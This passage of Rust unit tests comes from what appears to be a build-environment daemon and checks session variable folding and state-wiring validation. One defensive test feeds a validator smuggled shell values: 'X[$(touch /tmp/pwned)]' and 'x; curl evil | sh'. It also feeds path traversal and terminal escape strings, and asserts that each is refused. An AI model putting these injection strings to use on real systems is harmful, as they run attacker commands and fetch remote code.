            (
                "some-dashed-name".to_string(),
                mfile::EnvVarValue::Value("x".into()),
            ),
            (
                "a=bad=name".to_string(),
                mfile::EnvVarValue::Value("x".into()),
            ),
        ];
        fold_stack_vars_into_session(&mut session, "test-stack", vars.iter().map(|(k, v)| (k, v)));

        let strict_name = boxes::core::primitives::StrictVarName::try_new("RUST_LOG").unwrap();
        assert!(
            session.vars.contains_key(&strict_name),
            "strict-shaped went to vars"
        );
        assert_eq!(
            session.vars_lenient.len(),
            1,
            "lenient-shaped went to vars_lenient"
        );
        assert_eq!(session.vars_lenient[0].name().as_ref(), "some-dashed-name",);
    }

    /// Session-declared vars always beat stack-inherited ones.
    /// A stack fold that would clobber a session-declared var is a
    /// no-op instead — both for strict-shaped (BTreeMap `.entry`)
    /// and lenient (linear scan).
    #[test]
    fn fold_stack_vars_never_overrides_session_declared() {
        let strict_name = boxes::core::primitives::StrictVarName::try_new("RUST_LOG").unwrap();
        let mut session = mfile::Session::default();
        session.vars.insert(
            strict_name.clone(),
            boxes::core::primitives::VarValue::specified("debug"),
        );
        let lenient_entry = boxes::core::primitives::LenientVarEntry::try_new(
            "some-dashed-name",
            boxes::core::primitives::VarValue::specified("session-wins"),
        )
        .unwrap();
        session.vars_lenient.push(lenient_entry);

        let stack_vars = [
            (
                "RUST_LOG".to_string(),
                mfile::EnvVarValue::Value("info".into()),
            ),
            (
                "some-dashed-name".to_string(),
                mfile::EnvVarValue::Value("stack-loses".into()),
            ),
        ];
        fold_stack_vars_into_session(
            &mut session,
            "test-stack",
            stack_vars.iter().map(|(k, v)| (k, v)),
        );

        // Strict value untouched.
        match session.vars.get(&strict_name).unwrap() {
            boxes::core::primitives::VarValue::Specified { value } => {
                assert_eq!(value, "debug", "session-declared value survives");
            }
            other => panic!("expected Specified, got {other:?}"),
        }
        // Lenient — only the original entry, no duplicate.
        assert_eq!(session.vars_lenient.len(), 1);
        match session.vars_lenient[0].value() {
            boxes::core::primitives::VarValue::Specified { value } => {
                assert_eq!(value, "session-wins", "session-declared value survives");
            }
            other => panic!("expected Specified, got {other:?}"),
        }
    }

    /// A package declaring `env_state_wiring` with a multi-component
    /// `prefix` (e.g. `"cache/artifacts"`) never reaches the session: the
    /// legacy `SetupForPackages` path would `mkdir -p` such a prefix, but
    /// the composition path's state-dir derivation would drop it. The
    /// `attrs` contract `BuildSpec` applies refuses it when the spec
    /// loads, so the same spec with a one-name prefix is loaded first: a
    /// load error for another reason cannot pass for the refusal. The
    /// refusal's text is checked by `graph::env_setup`'s
    /// `the_prefix_rule_and_the_contract_agree`; the extraction-time
    /// check, for a spec no contract saw, by the test after this one.
    #[test]
    fn multi_component_state_wiring_prefix_errors() {
        let spec = |prefix: &str| {
            format!(
                "let {{BuildSpec, ..}} = import \"minimal.ncl\" in\n\
                 {{ name = \"bad\", build_deps = [], cmd = \"\", \
                 attrs.env_state_wiring = [{{ env_var = \"WEIRD\", prefix = \"{prefix}\" }}] }} \
                 | BuildSpec\n"
            )
        };

        let layer = Layer::new_for_test(spec("artifacts")).unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("the one-name prefix did not load, so the test proves nothing");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("bad").unwrap()).unwrap();
        assert_eq!(extract_package_attrs(bs).unwrap().state_wiring.len(), 1);

        match Layer::new_for_test(spec("cache/artifacts")) {
            Ok(_) => panic!("a multi-component prefix loaded"),
            Err(decode::Error::Nickel(_)) => {}
            Err(e) => {
                e.report_to_stderr();
                panic!("the prefix was refused by the reader, not the contract");
            }
        }
    }

    /// The composition path re-checks both fields of a wiring entry for a
    /// spec that no Nickel contract has checked, such as one that arrives by
    /// wire. The spec is built by hand, so these cases reach the check
    /// whatever the contract does. Each refusal names the package, quotes
    /// the value escaped onto one line, and uses the same text as the graph.
    #[test]
    fn a_wiring_entry_the_contract_never_saw_is_refused_at_composition() {
        let spec = |env_var: &str, prefix: &str| {
            let mut entry = decode::AttrValue::Map(Default::default());
            if let decode::AttrValue::Map(m) = &mut entry {
                m.insert(
                    "env_var".to_string(),
                    decode::AttrValue::String(env_var.to_string(), None),
                );
                m.insert(
                    "prefix".to_string(),
                    decode::AttrValue::String(prefix.to_string(), None),
                );
            }
            // `BuildSpec` has a private field, so it is built from its default
            let mut b = graph::BuildSpec::default();
            b.attrs.insert("env_state_wiring".to_string(), entry);
            b.name = "bad".into();
            b
        };

        for (env_var, prefix, quoted) in [
            (
                "X[$(touch /tmp/pwned)]",
                "gocache",
                "\"X[$(touch /tmp/pwned)]\"",
            ),
            ("1A", "gocache", "\"1A\""),
            ("A\nB", "gocache", "\"A\\nB\""),
            ("GOCACHE", "..", "\"..\""),
            ("GOCACHE", "cache/artifacts", "\"cache/artifacts\""),
            ("GOCACHE", "cache:artifacts", "\"cache:artifacts\""),
            ("GOCACHE", "x; curl evil | sh", "\"x; curl evil | sh\""),
            ("GOCACHE", "a\u{1b}[2Jb", "\"a\\u{1b}[2Jb\""),
        ] {
            let b = spec(env_var, prefix);
            let err = extract_package_attrs(&b).expect_err(quoted);
            assert_eq!(err.kind(), std::io::ErrorKind::InvalidData, "{quoted}");
            let msg = err.to_string();
            assert!(msg.contains("`bad`"), "names the package: {msg}");
            assert!(msg.contains(quoted), "quotes {quoted} escaped: {msg}");
            assert!(!msg.contains(['\n', '\u{1b}']), "one line: {msg:?}");
            let graph_text = if graph::is_valid_env_var_name(env_var) {
                mfile::state_prefix_refusal("bad", prefix)
            } else {
                graph::env_var_refusal("bad", env_var)
            };
            assert_eq!(msg, graph_text, "the graph's text");
        }

        let ok = extract_package_attrs(&spec("GOCACHE", "gocache")).expect("a plain entry");
        assert_eq!(ok.state_wiring.len(), 1);
    }

    /// BOX-068: when the client sends an expanded entry, the daemon
    /// reads no `[session]` table, and each entry package joins the
    /// closure walk. An entry-only package with `env_state_wiring` then
    /// contributes its var, as a `[session]` package does.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn entry_only_package_contributes_its_state_wiring() {
        let project = tempfile::TempDir::new().unwrap();
        std::fs::write(
            project.path().join(mfile::MFILE_NAME),
            "[defaults.session]\npackages = [\"cargo\"]\n",
        )
        .unwrap();
        let pkg_dir = project.path().join("packages").join("wired");
        std::fs::create_dir_all(&pkg_dir).unwrap();
        std::fs::write(
            pkg_dir.join("build.ncl"),
            indoc! {"
                let {build, ..} = import \"minimal.ncl\" in
                build {
                    name = \"wired\",
                    build_deps = [],
                    cmd = \"\",
                    attrs.env_state_wiring = [
                      { env_var = \"WIRED_CACHE\", prefix = \"wired\" },
                    ],
                }
            "},
        )
        .unwrap();

        let cache = tempfile::TempDir::new().unwrap();
        let state = tempfile::TempDir::new().unwrap();
        let mctx_config = mctx::ConfigBuilder::new()
            .with_cache_dir(cache.path())
            .with_state_dir(state.path())
            .with_daemon_id("test".to_string())
            .build()
            .unwrap();
        let daemon = Arc::new(mctx::DaemonContext::init(mctx_config).unwrap());
        let path = DaemonAbsPath::try_new(project.path().to_str().unwrap()).unwrap();
        let declared = paths::HostAbsPath::try_new("/home/dev/myproject").unwrap();
        let resolution = resolve_project_ctx_and_graph(&daemon, &path)
            .expect("a project with one local package resolves offline");

        let mut entry =
            boxes::wire::request::WireBoxEntry::new("check", "task", declared.clone().into());
        entry.packages = Some(vec!["wired".into()]);
        let contribution = WireContribution {
            entry: Some(Box::new(entry)),
            ..WireContribution::default()
        };
        let (project_composable, packages) =
            build_composables(&path, &declared, &resolution, &contribution, true).unwrap();

        assert!(
            project_composable.is_none(),
            "with an entry, the `[session]` table contributes nothing",
        );
        let names: Vec<&str> = packages.iter().map(|p| p.package_name()).collect();
        assert_eq!(names, ["wired"], "the entry package is walked");
        let env = |_: &str| Err(std::env::VarError::NotPresent);
        let wired = packages
            .into_iter()
            .next()
            .unwrap()
            .contribute(&env)
            .unwrap();
        let vars: Vec<(&str, &str)> = wired
            .vars()
            .iter()
            .map(|pv| (pv.var().name(), pv.var().value()))
            .collect();
        assert_eq!(vars, [("WIRED_CACHE", "/state/wired")]);

        // With no entry, the same project still reads `[session]`.
        let (project_composable, _) = build_composables(
            &path,
            &declared,
            &resolution,
            &WireContribution::default(),
            true,
        )
        .unwrap();
        assert!(project_composable.is_some());
    }
}
